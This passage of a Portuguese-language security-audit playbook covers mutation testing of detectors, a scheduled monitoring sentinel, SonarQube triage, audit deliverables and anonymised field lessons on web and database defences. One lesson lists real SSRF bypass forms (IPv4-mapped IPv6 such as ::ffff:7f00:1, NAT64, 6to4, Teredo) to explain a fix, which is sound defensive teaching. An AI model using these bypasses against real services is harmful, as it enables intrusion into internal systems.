3. **Stack local que RECUSA produção**: dump schema-only do vivo + seed (varrido por segredos antes de commitar), com trava explícita contra ref de produção. Nela rodam o e2e, o fuzzing da OpenAPI (Schemathesis), as matrizes de autorização (rota × papel; recurso × papel) e a bateria de ataques de pagamento.
4. **Provas de migration pelo rito** (§5.7): pré-condição + prova de ida e volta em subtransação desfeita.
5. **Mutantes** (§5.10): a prova da prova.
6. **Vigilância contínua no ar** (§5.11): o verde de hoje vigiado toda semana.
7. **A vigia da vigia**: a própria sentinela tem a sua suíte (num caso real, ~650 testes só dos coletores e checks da vigia) — o instrumento também erra (regra 2).

### 5.10 Mutantes — a prova da prova

Prova que nunca reprovou não prova nada (regra 4). Todo detector novo é sabotado de propósito:

- **Runner genérico de ~40 linhas**: uma lista de `[nome, trecho-exato-original, trecho-mutado]`; para cada mutante, troca o trecho no alvo, roda o teste, e o teste TEM de reprovar; o alvo é restaurado no fim, mesmo com erro; antes de tudo, o original tem de passar. Trecho que não existe no alvo é erro do mutante, não "mutante morto".
- **Mutante que o teste deixa passar** = prova vácua (conserte a prova) OU equivalente de verdade — e então é DECLARADO, com justificativa de uma linha, e esperado passar. Equivalente não declarado é prova vácua até prova em contrário.
- **Em migrations, mute as duas direções**: o conserto (o revoke some, o ramo mínimo vaza um campo a mais, o teto sobe) E o estado de ANTES (a pré-condição tem de travar quando o banco não está como a medição viu).
- **Mutante de comportamento vale mais que de texto**: o mutante é reprovado pelo RESULTADO errado (série com 12 dias em vez de 14, faixa em UTC, `>` no lugar de `>=`), não por um grep no fonte.
- Ordem de grandeza de um caso real: ~30 mutantes numa migration de ACL (3 equivalentes declarados), ~10 por edge sensível, ~5 no front da mesma feature — todos mortos; o único que sobreviveu sem declaração virou um teste novo que o matou.

### 5.11 Vigilância contínua — a sentinela

O relatório do pente-fino é um retrato; o que impede o verde de apodrecer é uma vigia que roda sozinha (CI agendado — independe de máquina ligada) e entrega por canal independente (push/alerta, não um log que ninguém abre):

- **Regressão semanal + sinais diários**: o catálogo inteiro vira um placar por bloco; cada ponto automatizável vira um check re-rodável.
- **"Não-medido" é um estado visível, nunca verde falso**: todo coletor tem controle de cegueira — o varredor que não enxerga NADA (zero funções, zero rotas) reprova a si mesmo em vez de reportar "nenhum problema".
- **As defesas aplicadas viram medição viva**: uma função no banco (executável só pelo papel de serviço) re-mede as policies, os grants e as constraints que os consertos criaram. Se alguém derrubar uma defesa — um `create or replace` que ressuscita um grant, uma policy afrouxada — a vigia acusa na semana, com o nome da defesa.
- **Validade de credencial vigiada**: a vigia guarda as datas de expiração dos tokens e alerta ~14 dias ANTES de vencer — a rede deixa de ser reativa (gritar depois que o backup quebrou por token morto) e vira proativa.
- **Vermelho de severidade alta abre issue sozinho** no tracker, com a condição de fechamento executável.
- **Evolução só por código revisado**: a vigia nunca se automodifica por IA; check novo entra pelo mesmo rito do resto.

---

## 6. SonarQube — operacional e triagem
- Subir local: `docker run -d --name sonarqube -p 9000:9000 sonarqube:community` (trocar admin/admin).
- Scanner: `docker run --rm -v "$PROJ:/usr/src" sonarsource/sonar-scanner-cli -Dsonar.host.url=http://host.docker.internal:9000 -Dsonar.token=$TOKEN -Dsonar.projectKey=<projeto>`
- **Dois tokens**: um de análise (CI/scan) e um de usuário (para marcar via API). Nunca o de admin no CI.
- Triagem, nesta ordem:
  1. Separe produto de fixture/teste antes de contar (muitos "críticos" moram em teste).
  2. Agrupe por regra: 80 achados da mesma regra = 1 lote mecânico.
  3. Hotspot ≠ vulnerabilidade: leia o código e decida.
  4. Falso positivo/won't-fix com **justificativa escrita** via API: `POST /api/issues/do_transition` + `POST /api/issues/add_comment`; hotspot: `POST /api/hotspots/change_status` (REVIEWED/SAFE) + comentário.
- Atenção ao modo do painel (MQR conta por impacto; números diferem das métricas clássicas).
- Meta de lançamento: 0 vulnerabilidades reais, 0 hotspots não revisados, 0 segredos. Re-scan depois de cada lote.

### Avisos de linter/advisor em geral
Classifique cada um: (a) achado real → issue; (b) intencional → documente onde o linter não alcança (comment on table, comentário no código, justificativa no scanner); (c) falso positivo → marque com justificativa. Zerar warning piorando a segurança (abrir policy, tirar SECDEF) é teatro.

---

## 7. Entregáveis

1. **Matriz de aplicabilidade** (Fase 0) com as flags do perfil.
2. **Relatório** (TXT/PDF/doc), nesta ordem:
   - Veredito **GO / NO-GO** em uma linha + placar por bloco (A–Q: ✅ / ❌ / ◐ / ⏳ / ❔ / N/A).
   - O que a auditoria **não** é (pentest, certificação, parecer jurídico) e o escopo combinado (§0).
   - Saídas das ferramentas (Sonar, audit, gitleaks, advisors, Lighthouse mediana, headers, axe).
   - Achados por severidade, cada um com os cinco campos do modelo de evidência.
   - **Erros do próprio auditor** (sempre — relatório só de acertos é marketing).
   - Listas **A** (controles provados, com tipo de prova e data) / **B** (prontos aguardando gatilho externo) / **C** (decisões abertas do dono).
3. **Issues** no tracker, uma por achado, com condição de fechamento executável.
4. **Prompt único** para quem codifica, por lote (Fase 5).
5. **Guardas vivas**: testes de contrato, checks no CI, sentinelas e alertas — o que garante que o verde de hoje não vira vermelho amanhã.

---

## 8. Lições de campo (casos reais, anonimizados — confira sempre)

- **Rate limit "todas as requisições" = erro 1015 para visitante legítimo.** A landing fazia 250 requisições ao rolar; regra de 100/10 s por IP bloqueava quem rolava rápido, e as imagens tomavam 429. Sintomas que pareciam bugs diferentes ("imagens somem", "aparece texto no lugar da imagem", "F5 piora") eram a mesma causa: o navegador mostrava o `alt` das imagens bloqueadas. **Dois sintomas, procure uma causa.**
- **Lighthouse não pega isso**: ele carrega a página uma vez. Sempre role a página inteira no navegador real e dê F5 várias vezes olhando o Network.
- **Profile antes de culpar**: o TBT alto não era decodificação nem blur — era layout do documento inteiro; `content-visibility` resolveu.
- **Logs de auth podem estar vazios** (`auth.audit_log_entries` = 0): quem assume que "o Supabase guarda" descumpre o Marco Civil.
- **Conta de teste do e2e era admin em produção**, com senha que já tinha vazado no git.
- **Backup "diário" dependia do PC do dono estar ligado** às 03:00 — e ninguém saberia se falhasse.
- **Crons por minuto dominam o banco**: varrer tudo a cada minuto não escala; marca d'água + passada completa de hora em hora.
- **Gates envelhecem**: provedor trocado/banido deixa gates e textos órfãos — revalide antes de cobrar.
- **Terminal corrompe UTF-8**: migration se aplica do arquivo, nunca retranscrita.
- **Deploy BUILDING ≠ no ar**: confirme READY pela API antes de medir "depois".
- **Recursos de CDN "de performance"** (Early Hints, Rocket Loader, Bot Fight) mudam o comportamento: meça cada um no navegador real; o script do Bot Fight custa 100–300 ms.
- **O e2e rodava contra o banco de PRODUÇÃO** (front local, `.env` de produção) e gravava valores fixos na régua de risco viva (uma taxa de negócio zerada virava um valor fixo antigo). Confira para onde cada bateria aponta; trava que recusa o ref de produção, e teste nunca impõe número de negócio (lê e devolve).
- **Migration sem base local**: as migrations históricas não constroem um banco do zero (correções de dado, provas que exigem linha, pinos de md5). A stack de teste nasce de um `supabase db dump` (schema-only) do vivo + seed — varrido por segredos antes de commitar.
- **Prova de migration com contagem GLOBAL quebra no vivo**: o espelho vazio passa, o banco real tem linhas elegíveis (ex.: registros de teste antigos) e o total diverge. A prova conta a base viva antes das fixtures e afirma `base + fixture`. Foi o rito (apply com prova embutida) que barrou — o auditor tinha aprovado.
- **Upload público sem limpeza de metadados**: allowlist de MIME e limite de bytes não bastam — foto de celular publica o GPS de quem fotografou.
- **Premissa não medida passa na revisão de quem escreveu.** "A renovação da assinatura já fica bloqueada pelo gatilho" — mas quem renovava era o PSP, sem criar linha no banco. Toda afirmação sobre o que outro sistema faz se mede (grep no código que integra, ou o evento real).
- **O irreversível antes do ponto sem volta.** Um encerramento de conta cancelava no PSP, apagava arquivos e banía o login antes da função que confere as pendências e anonimiza. Uma pendência nascida nesse meio-tempo deixaria a conta banida e não encerrada. Ordem certa: a decisão atômica primeiro; os efeitos externos depois, idempotentes e com nova tentativa.
- **Três das quatro contas que controlavam a produção estavam sem 2FA** (git, banco e DNS/CDN; só a hospedagem tinha). Ninguém pensa nisso auditando código: quem toma a conta do provedor não precisa de vulnerabilidade nenhuma no app. Por isso F184 vem antes de qualquer pentest.
- **`create or replace function` PRESERVA o ACL antigo**: fechar uma função pública exige `revoke` explícito de `public/anon/authenticated` — recriar o corpo não tira o grant de ninguém. A prova de privilégio (negativo: 42501; positivo: o papel de serviço executa) pega isso; a leitura do diff, não.
- **Anti-enumeração de verdade é resposta CONSTANTE**: uma única constante no código responde "se esse e-mail tiver cadastro, enviamos" para existente e inexistente; o trabalho roda em segundo plano (o tempo também não pode diferenciar); e ESTOURAR o limite responde o mesmo 200 — um 429 que só aparece para e-mail cadastrado é um oráculo. O balde do limite usa o hash do identificador normalizado, nunca o e-mail em claro.
- **Migration que fecha superfície usada pelo front antigo tem ORDEM de deploy**: sobe primeiro o front compatível com os dois formatos, e a migration logo depois — aplicar antes quebra o cliente antigo que está no ar; esquecer a migration deixa a brecha aberta. A janela entre os dois fica declarada e fail-safe (a feature nova degrada em silêncio, nunca abre buraco).
- **Cerca de SSRF sem parser de IPv6 é meia cerca**: `::ffff:7f00:1` (127.0.0.1 mapeado), NAT64, 6to4 e Teredo passavam por uma cerca que só olhava IPv4 e nomes; e quando o runtime não tinha resolvedor de DNS, a cerca degradava para "só a forma da URL" e o fetch saía. Conserto: parser real de IPv6 fail-closed, registro DNS que não é IP recusado, e um resolvedor SEMPRE presente (DoH como reserva), com prazo.
- **Fail-open se esconde no tratamento de ERRO de leitura**: `if (error) seguir em frente` numa checagem de bloqueio/limite libera exatamente quando o banco cai. Falha FECHA: erro ao ler recusa (503), só `data === true` explícito libera, e segredo de cron se compara em tempo constante. Mutante canônico: derrube a leitura e exija a recusa.
- **Filtro de data que converte a coluna mata o índice**: `(col at time zone tz)::date = x` força varredura da tabela; reescrever como FAIXA sobre a coluna crua (meia-noite local do primeiro dia até a do dia seguinte ao último) atravessa o índice existente e deixou o resumo de um painel ~85× mais barato (157 ms → 1 ms por chamada) sem cache e sem tabela nova. Antes de materializar ou cachear, conserte o jeito de LER.
- **O custo que domina não é a venda, é o painel**: no teste de carga, os caminhos de venda custavam 1–10 ms de CPU de banco por requisição; o dashboard/analytics, 60–150 ms — 10 a 100 vezes mais. Dimensione (e otimize) pelo painel, e carregue entre máquinas o número portável: CPU-ms de banco por requisição, não o RPS da sua máquina local.
- **Teste de carga em laço fechado acha o TETO, não simula o dia**: N usuários sem tempo de pensar equivalem a uma base muito maior de usuários reais; registre junto o critério de "aguenta" (p95, taxa de erro) e os limites do ambiente (stack local, pool de conexões, runtime de dev) — número sem limite declarado vira promessa.
- **Token de capability (link de cancelar/gerenciar sem conta)**: guarde só o hash; a consulta nunca fica exposta direto ao banco por `anon` sem limite — vai atrás de uma borda com limite por IP; depois de consumido, devolve o MÍNIMO (id e estado — não produto, valor nem cartão); "reenviar" = emitir token NOVO (o antigo morre), só para o e-mail da compra, com teto por pedido.
- **Código de recuperação de MFA deixou de ser de uso único SOB CORRIDA**: o teste sequencial passava; dois usos simultâneos do mesmo código passavam os dois. Toda invariante de uso único se prova com requisições CONCORRENTES, não em fila.
